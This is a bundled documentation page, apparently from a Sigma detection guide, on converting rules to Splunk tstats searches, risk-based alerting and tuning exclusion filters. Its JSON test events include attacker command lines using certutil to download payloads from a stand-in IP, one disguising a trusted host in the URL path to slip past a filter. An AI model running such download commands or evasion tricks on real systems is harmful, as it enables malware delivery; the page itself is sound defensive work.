var e=`---
icon: splunk
title: Hunting and tuning
description: Search data models, score risk, and tune Splunk detections without editing rules.
badges: ["tstats", "RBA", "filters", "savedsearches"]
---

> [!TIP] Do this
> 1. Convert process rules with \`-p splunk_cim -f data_model\` so they run on \`tstats\`, and keep Sysmon-only rules as raw searches.
> 2. Send behaviour rules to the risk index with a score from their Sigma \`level\`, and page on the risk incident rule.
> 3. Cap score stacking per source before you trust the risk incident rule, and throttle only that rule.
> 4. Keep environment facts (scanners, jump hosts) in lookups and per-rule exceptions in [Sigma filters](/docs/pipelines/filters).

This page starts after the [Splunk guide](/docs/splunk), once your rules are converted, scheduled and shipped.

## Data models and tstats

A plain search extracts fields at search time, so \`Image|endswith\` becomes a leading wildcard and Splunk reads every event in the window. The [Common Information Model](https://docs.splunk.com/Documentation/CIM/latest/User/Overview) (CIM) solves this in two steps. Add-ons map each vendor's fields onto shared names, so [Sysmon](/docs/sources)'s \`Image\` and the path field of your EDR (endpoint detection and response) both become \`Processes.process_path\` in the \`Endpoint\` data model. [Data model acceleration](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels) then builds summaries of those fields in the background. When you run \`tstats\`, it searches the summaries instead of the raw events, which is usually much faster.

In the [Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk), the \`splunk_cim\` [pipeline](/docs/pipelines) renames Sigma fields to data model fields and the \`data_model\` output format wraps the result in \`tstats\`. The live editor shows the default format, so this is \`sigma convert -t splunk -p splunk_cim -f data_model\` for a certutil rule, with line breaks added.

\`\`\`spl [sigma-cli output, data_model format]
| tstats summariesonly=false allow_old_summaries=true fillnull_value="null"
    count min(_time) as firstTime max(_time) as lastTime
    from datamodel=Endpoint.Processes
    where Processes.process_path="*\\\\certutil.exe" Processes.process="*urlcache*"
    by Processes.process Processes.dest Processes.process_current_directory
       Processes.process_path Processes.process_integrity_level
       Processes.original_file_name Processes.parent_process
       Processes.parent_process_path Processes.parent_process_guid
       Processes.parent_process_id Processes.process_guid Processes.process_id
       Processes.user
| \`drop_dm_object_name(Processes)\`
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(firstTime)
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(lastTime)
\`\`\`

The \`by\` clause gives one row per distinct command line. \`summariesonly=false\` reads raw events for any range acceleration hasn't summarised yet, which is slower but complete. Pass \`-O summariesonly=true\` only when your scheduled window ends a few minutes in the past, so the summaries have caught up.

> [!FIELD] Splunk Threat Research, 2024
> Splunk's own content routes this choice through a [\`summariesonly_config\` macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml), added in June 2024, whose shipped value is \`false\`. The vendor that wrote \`tstats\` chose completeness by default. A detection that misses the newest ten minutes of data is the kind of gap that goes unnoticed until an incident review.

## Fields outside the data model

The data model is a fixed schema, and the \`Endpoint.Processes\` dataset has no field for a file's description, its company name or its hashes as Sysmon writes them. The \`splunk_cim\` pipeline refuses any Sigma field it can't map, so your conversion fails loudly instead of giving you a search that can't match.

The rule below hunts for a renamed copy of certutil by checking both the PE header's original file name and its description. Switch the target menu between \`splunk\` and \`splunk@splunk_cim\` and compare the results.

\`\`\`sigma live targets="splunk,splunk@splunk_cim" focus="8-10"
title: Renamed certutil downloads a file
id: 0b7c2e5a-4f1d-4b8e-9c3a-6d2e1f0a9b84
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    - OriginalFileName: 'CertUtil.exe'
    - Description: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains: 'urlcache'
  filter_main_name:
    Image|endswith: '\\certutil.exe'
  condition: all of selection_* and not filter_main_name
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "The real certutil in System32 downloads a file under its own name", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "A renamed copy of certutil hashes a file without downloading anything", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -hashfile a.exe SHA256"}
]
\`\`\`

The plain \`splunk\` target converts both branches. The \`splunk_cim\` target stops with an error that lists the fields it supports for process creation, and \`Description\` isn't among them. If you delete the \`Description\` line, the CIM conversion succeeds, because \`OriginalFileName\` maps to \`Processes.original_file_name\`.

You want that error, as it forces a decision per rule. Keep rules on Sysmon-only fields as raw searches against the Sysmon index, and move rules on common process fields to \`tstats\`, where they also cover every EDR that feeds the data model.

> [!WARNING] Regular expressions run after tstats
> You can't put a \`|re\` modifier inside a \`tstats\` \`where\` clause. The backend moves it to a \`| regex\` command after \`tstats\`, so the summaries return every row that matches the other conditions first. If your rule's only strong condition is a regular expression, you get no speed from the data model.

## Hunting in Splunk

Convert SigmaHQ's [\`rules-threat-hunting/\`](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting) and run them over 30 days as a list of leads. A converted rule says which events match, so add the stacking yourself to find the rare ones. This hand-written query counts the hosts that ran each parent and child pair.

\`\`\`spl [hand-written hunt]
| tstats summariesonly=true count dc(Processes.dest) as hosts
    from datamodel=Endpoint.Processes
    where Processes.process_name IN ("certutil.exe", "mshta.exe", "rundll32.exe")
    by Processes.parent_process_name Processes.process_name
| where hosts < 3
| sort hosts
\`\`\`

Start at the pairs seen on one or two hosts. When the hunt finds something real, write the narrow version back into Sigma so it runs on every backend.

## Risk-based alerting

Behaviour rules such as "certutil downloaded a file" match benign activity every day. In [risk-based alerting](https://github.com/splunk/rba) (RBA), each rule writes a scored risk event against a host or user into the risk index, and a separate risk incident rule fires when one object collects enough risk or enough distinct rules in a window. Enterprise Security 8 calls risk events [intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings) and notables findings. [Weak signals](/docs/operating-model/scoring#chaining-weak-signals) covers the method.

Sigma has no risk score field, so map \`level\` to a score yourself. A workable start is the bands Splunk's [contentctl](https://github.com/splunk/contentctl) uses to derive severity from a score, read in reverse.

| Sigma \`level\` | Risk score | Treatment |
|---|---|---|
| \`informational\` | 0 to 20 | Risk only, often not worth writing |
| \`low\` | 21 to 40 | Risk only |
| \`medium\` | 41 to 60 | Risk only, the bulk of behaviour rules |
| \`high\` | 61 to 80 | Risk, and a finding if it fires alone |
| \`critical\` | 81 to 100 | Finding immediately |

The backend's \`savedsearches\` format writes the search, and you add the risk action. This stanza is hand-written in the shape contentctl generates for ESCU detections.

\`\`\`ini [savedsearches.conf (hand-written)]
[Certutil download]
action.risk = 1
action.risk.param._risk_message = certutil downloaded a file on $dest$ as $user$
action.risk.param._risk = [{"risk_object_field": "dest", "risk_object_type": "system", "risk_score": 50}, {"risk_object_field": "user", "risk_object_type": "user", "risk_score": 50}, {"threat_object_field": "process", "threat_object_type": "process"}]
\`\`\`

> [!FIELD] Splunk Threat Research, 2023
> ESCU's risk incident rule [Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml) fires when four or more distinct rules hit one host. Its notes say a count of four or five was "decent in a lab" and may need raising in production. Even the authors treat the threshold as a starting point, so measure yours against a month of your own risk index.

One rule firing a hundred times can still cross the threshold alone. Adopt the RBA community's [score stacking limit](https://github.com/splunk/rba/blob/main/docs/searches/limit_score_stacking.md), or count distinct rules instead of summing scores. [Throttle](/docs/splunk#throttle-per-host) the risk incident rule per entity and leave risk rules unthrottled, as repetition is what the incident rule judges.

> [!TIP] Stop the sliding-window repeats
> A rolling window fires the same host again as each risk event arrives and as old ones age out. The RBA community's [deduplication method](https://github.com/splunk/rba/blob/main/docs/searches/deduplicate_notables.md) runs every 5 to 30 minutes over about 30 days of findings, records \`alert=yes\` or \`alert=no\` per entity in a lookup, and lets a finding through only when something about that entity changed.

> [!TIP] Score threat objects by rarity
> A command line seen on one laptop this week deserves more points than one seen on 400 servers. The [threat object prevalence](https://github.com/splunk/rba/blob/main/docs/searches/threat_object_prevalence.md) search runs \`| from datamodel Risk.All_Risk\` over at least 7 days and counts users, hosts and rules per threat object, so your incident rule can weight rare objects up and fleet-wide ones down without editing a single Sigma rule.

## Lookups or Sigma filters

| Exclusion | Home | Owner |
|---|---|---|
| Vulnerability scanners, jump hosts, VIP users | Lookup, read by the rule's \`_filter\` macro | Asset team, outside Git |
| "The deployment agent runs certutil against our package server" | [Sigma filter](/docs/pipelines/filters) next to the rule | Detection team, reviewed in the pull request |

A lookup edited in the Splunk UI has no review and no history, so keep one-rule [false positives](/docs/first-rule#prove-it-with-events) out of it. The rule below catches certutil downloads, with a filter for the deployment agent that fetches from \`pkg.contoso.com\`. Look at the filter tab and the events.

\`\`\`sigma live tutorial targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\\\Windows\\\\ccmcache\\\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\\\Temp\\\\a.msi SHA256"}
]
\`\`\`
\`\`\`yaml filter focus="9-10"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    CommandLine|contains: 'pkg.contoso.com'
  condition: not selection
\`\`\`

The deployment agent stops alerting, and so does the second attack, as the attacker put \`pkg.contoso.com\` in the path of their own URL.

Before reading on, try to fix the filter so that the deployment agent stays quiet and both attacks fire. Look for a field in the agent's event that the attacker's command line cannot change, and anchor the URL so it must start with the package server.

## The fixed filter

Tie the exclusion to two facts. The parent must be the deployment agent, and the URL must start with the package server's scheme and host.

\`\`\`sigma live targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\\\Windows\\\\ccmcache\\\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\\\Temp\\\\a.msi SHA256"}
]
\`\`\`
\`\`\`yaml filter focus="9-11"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    ParentImage|endswith: '\\CCM\\CcmExec.exe'
    CommandLine|contains: ' https://pkg.contoso.com/'
  condition: not selection
\`\`\`

All four events now behave as expected. You need the leading space in \`' https://pkg.contoso.com/'\`, as it requires the URL to begin as its own argument, so \`http://203.0.113.7/pkg.contoso.com/\` doesn't satisfy it. If you switch to \`splunk@splunk_cim\`, the same filter becomes \`Processes.parent_process_path\` and \`Processes.process\` terms inside the data model search.

## Learning from ESCU

Splunk's [security_content](https://github.com/splunk/security_content) repository, shipped as ESCU (Enterprise Security Content Update), is the best reference for a finished Splunk detection. It uses its own YAML with SPL, and most detections share one shape.

\`\`\`spl [ESCU pattern]
| tstats \`security_content_summariesonly\` count min(_time) as firstTime
    from datamodel=Endpoint.Processes
    where Processes.process_name="certutil.exe" Processes.process="*urlcache*"
    by Processes.dest Processes.user Processes.process
| \`drop_dm_object_name(Processes)\`
| \`certutil_download_filter\`
\`\`\`

Copy four habits. Each detection has a \`type\` (\`TTP\` creates findings, \`Anomaly\` only adds risk, \`Hunting\` runs by hand, \`Correlation\` reads the risk index). Each search ends in a \`_filter\` macro, shipped as \`search *\`, so local allow-lists survive content updates. Each lists \`drilldown_searches\`, and each has \`tests\` that replay [splunk/attack_data](https://github.com/splunk/attack_data). When you convert a Sigma rule, compare its \`where\` clause with the ESCU detection for the same technique, such as [Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml), and borrow its risk objects and drilldowns.

> [!FIELD] Microsoft Threat Intelligence, 2023
> Microsoft [reported](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/) that Volt Typhoon relied almost exclusively on living-off-the-land techniques. In December 2026, 25 of the 46 detections in Splunk's [Volt Typhoon analytic story](https://github.com/splunk/security_content/blob/develop/stories/volt_typhoon.yml) searched \`Endpoint.Processes\`, so without process creation data in the data model more than half the story cannot run.

## References

- [pySigma Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk)
- [Splunk CIM overview](https://docs.splunk.com/Documentation/CIM/latest/User/Overview)
- [Splunk: Accelerate data models](https://docs.splunk.com/Documentation/Splunk/latest/Knowledge/Acceleratedatamodels)
- [Splunk RBA community repository](https://github.com/splunk/rba)
- [Splunk ES 8: Findings and intermediate findings](https://help.splunk.com/en/splunk-enterprise-security-8/administer/8.0/findings)
- [Splunk contentctl](https://github.com/splunk/contentctl)
- [Splunk security_content (ESCU)](https://github.com/splunk/security_content)
- [ESCU: Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml)
- [ESCU: Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml)
- [ESCU: summariesonly_config macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml)
- [splunk/attack_data](https://github.com/splunk/attack_data)
- [SigmaHQ threat hunting rules](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting)
- [Microsoft: Volt Typhoon targets US critical infrastructure](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/)
- [Splunk: Volt Typhoon analytic story](https://github.com/splunk/security_content/blob/develop/stories/volt_typhoon.yml)
- [Sigma filters](/docs/pipelines/filters)
- [Splunk RBA community: Deduplicate notable events](https://github.com/splunk/rba/blob/main/docs/searches/deduplicate_notables.md)
- [Splunk RBA community: Threat object prevalence](https://github.com/splunk/rba/blob/main/docs/searches/threat_object_prevalence.md)
- [Splunk RBA community: Limit score stacking](https://github.com/splunk/rba/blob/main/docs/searches/limit_score_stacking.md)
`;export{e as default};
//# sourceMappingURL=tuning-pbIYKh9N.js.map